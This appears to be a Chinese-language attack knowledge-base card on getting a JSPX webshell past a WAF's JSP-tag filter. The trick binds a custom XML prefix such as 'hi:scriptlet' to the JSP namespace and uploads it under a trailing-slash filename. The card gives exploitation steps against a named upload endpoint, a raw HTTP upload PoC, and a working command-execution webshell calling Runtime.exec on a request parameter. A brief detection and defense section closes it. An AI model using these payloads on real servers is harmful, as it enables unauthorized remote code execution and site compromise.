---
id: web-generic-file-upload-jspx-custom-namespace-prefix-scriptlet-waf-bypass
title: JSPX 自定义命名空间前缀绕过 JSP 标记检测：把 <jsp:scriptlet> 写成 <hi:scriptlet> 绑定 JSP/Page 命名空间，上传 .jspx 后容器照常执行
type: scenario
domain: web
path: web/generic/file-upload
technique: jspx-custom-namespace-prefix-scriptlet-waf-bypass
aliases:
- JSPX 命名空间绕过
- 自定义命名空间替换 jsp 关键字
- hi:scriptlet
- bbb:root JSP/Page
- jsp 标记检测绕过
- xmlns 绑定 JSP 命名空间
tags:
- web
- file-upload
- jspx
- xml
- namespace
- waf-bypass
- webshell
- jsp
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V824
  verified_at: '2026-11-15T17:42:46+08:00'
  notes: '已对照原文与16图核对：img07/08 证明 <% 与 <jsp:scriptlet> 被 WAF 拦截；img10 请求 filename=1.jspx/、body 为 hi 命名空间 JSPX，响应回显 /static/upload/code....jspx；img11 访问回显 900；img09 为参考的 bbb:root xmlns:bbb=JSP/Page version=1.2 + Runtime.exec(getParameter) 写法，卡片均一致。上传接口 /declare/declare/uploadCode（img07/08 请求行）、code+学号重命名规则与原文一致。affected_versions 未设正确（原文无组件版本）。dedup：与 jspx-xml-pi-entity-cdata 卡（保留 jsp: 前缀、PI/CDATA/实体拆词）机制不同，force 新增成立；尾斜杠场景由既有 verified 卡覆盖，跳过合理。未实际复现。'
---

## 一句话结论

WAF 通常按字面匹配 `<%`、`<jsp:scriptlet>`、`<%@` 等 JSP 标记，但 JSPX 是 XML 文档，JSP 动作元素由命名空间 URI `http://java.sun.com/JSP/Page` 决定，前缀名可以任意取：把 `<jsp:scriptlet>` 写成 `<hi:scriptlet>`（根元素声明 `xmlns:hi="http://java.sun.com/JSP/Page"`），WAF 的正则匹配不到 `<jsp:` 而放行，Tomcat/Jasper 按命名空间解析后仍把它当 scriptlet 编译执行，上传 `.jspx` 即获得代码执行。

## 原理

- **JSPX 的语义由命名空间决定**：JSPX 用 XML 语法表达 JSP。`<jsp:root xmlns:jsp="http://java.sun.com/JSP/Page" version="1.2">` 是标准写法，但 XML 命名空间的语义只与 URI 绑定、与前缀字符串无关；任何前缀（`hi`、`bbb` 等）绑定到同一 URI 后，该前缀下的 `scriptlet`、`directive.page` 等元素与 `jsp:` 前缀完全等价。
- **检测面与解析面的差异**：WAF 对上传文件做内容正则/关键字匹配时，看到的是原始 XML 文本 `hi:scriptlet`、`hi:directive.page`，不命中黑名单中的 `jsp:`/`<%@` 特征；Jasper 先把文档当 XML 解析、按命名空间 URI 解析出 JSP 元素，再把 scriptlet 内容交给 Java 编译器，语义没有任何削弱。
- **与"jspx 标记拆分"绕过的区别**：PI/数字实体/CDATA 等手法是在保留 `jsp:` 前缀的前提下把 Java 关键字切碎（见关联卡）；本手法是换前缀名，让容器按 URI 解析，WAF 即使按 XML 解析但只看前缀字面量也会漏。
- **落地条件**：文件需以 `.jspx`（XML 语法 JSP）上传并被容器按 JSPX 处理；原文先用文件名尾斜杠绕过 WAF 的扩展名判断（`1.jspx/`，后端规范化后落盘 `.jspx`，见关联卡）。若 WAF 同时对 `xmlns:...=http://java.sun.com/JSP/Page` 做检测，则需要换写法或配合其他编码绕过。
- **执行验证**：原文 `<hi:scriptlet>out.println(30*30);</hi:scriptlet>` 上传后访问回显 `900`；参考写法 `<bbb:root xmlns:bbb="http://java.sun.com/JSP/Page"><bbb:scriptlet>Runtime.getRuntime().exec(request.getParameter("mr6"))</bbb:scriptlet></bbb:root>` 可直接命令执行。

## 触发条件

- 上传点允许 `.jspx`（后端扩展名白/黑名单可绕过，如尾斜杠、双后缀等）。
- WAF 以字面量匹配 `<%`、`<jsp:` 等 JSP 标记，但不解析 XML 命名空间或只按前缀名判定。
- 目标容器支持 JSPX（Tomcat Jasper 默认支持 XML 语法 JSP）。
- 上传目录可 Web 访问且容器未禁止 JSPX 执行。

## 利用步骤

1. 确认上传接口与文件保存规则（原文接口 `/declare/declare/uploadCode`，文件被重命名为 `code<学号>.<最后点号后后缀>`，不限制后缀）。
2. 用尾斜杠等手法绕过 WAF 的扩展名判定：`filename="1.jspx/"`，后端规范化后按 `.jspx` 落盘（原文响应回显 `/static/upload/code....jspx`）。
3. 上传自定义命名空间 JSPX：根元素 `<hi xmlns:hi="http://java.sun.com/JSP/Page">`，代码写在 `<hi:scriptlet>` 内；先用 `out.println(30*30)` 验证执行。
4. 访问返回的文件路径，确认输出 `900`；换成 `Runtime.getRuntime().exec(request.getParameter("x"))` 或继续写最终 shell（见关联卡）。

## PoC

```text
POST /declare/declare/uploadCode HTTP/1.1
Content-Type: multipart/form-data; boundary=hi

--hi
Content-Disposition: form-data; name="file"; filename="1.jspx/"
Content-Type: image/jpeg

<hi xmlns:hi="http://java.sun.com/JSP/Page">
    <hi:scriptlet>
        out.println(30*30);
    </hi:scriptlet>
</hi>
--hi--
```

```text
# 访问落盘文件，响应体为
<hi xmlns:hi="http://java.sun.com/JSP/Page"> 900 </hi>
```

可执行版（参考 yzddmr6 的写法）：

```xml
<bbb:root xmlns:bbb="http://java.sun.com/JSP/Page" version="1.2">
    <bbb:scriptlet>
        Runtime.getRuntime().exec(request.getParameter("mr6"));
    </bbb:scriptlet>
</bbb:root>
```

## 变体与关联

- 保留 `jsp:` 前缀、靠 PI/数字实体/CDATA 拆散关键字的 JSPX 绕过见 [[web-generic-file-upload-jspx-xml-pi-entity-cdata-waf-bypass]]；本卡是"换前缀别名"，两者可叠加。
- 文件名尾斜杠绕过扩展名检测见 [[web-generic-file-upload-filename-trailing-slash-waf-extension-bypass]]。
- EL 表达式 `${Runtime.getRuntime().exec(...)}` 是另一条无 `<%` 的代码执行路线，但原文环境中被 WAF 的一句话说检测拦下；变形空间见 [[web-generic-file-upload-jsp-java-unicode-escape-waf-bypass]] 等 JSP 标记绕过卡。
- 落地后写最终 shell 的多层 Base64 手法见 [[web-generic-file-upload-jsp-base64-multilayer-dropper-write-shell]]。

## 检测与防御

- 检测：上传内容中出现任意前缀绑定 `http://java.sun.com/JSP/Page` 的 XML 命名空间声明、`*:scriptlet`/`*:directive.page` 元素；`.jspx`/`.tagx` 文件上传；上传目录新增可执行 JSP 文件。
- 防御：WAF/内容检测按 XML 解析后检查命名空间 URI 与元素本地名，而不是只匹配 `jsp:` 前缀；上传白名单只允许图片等必要类型并对内容做真实类型检测；上传目录禁止脚本执行；对尾斜杠/多后缀文件名先规范化再判定。
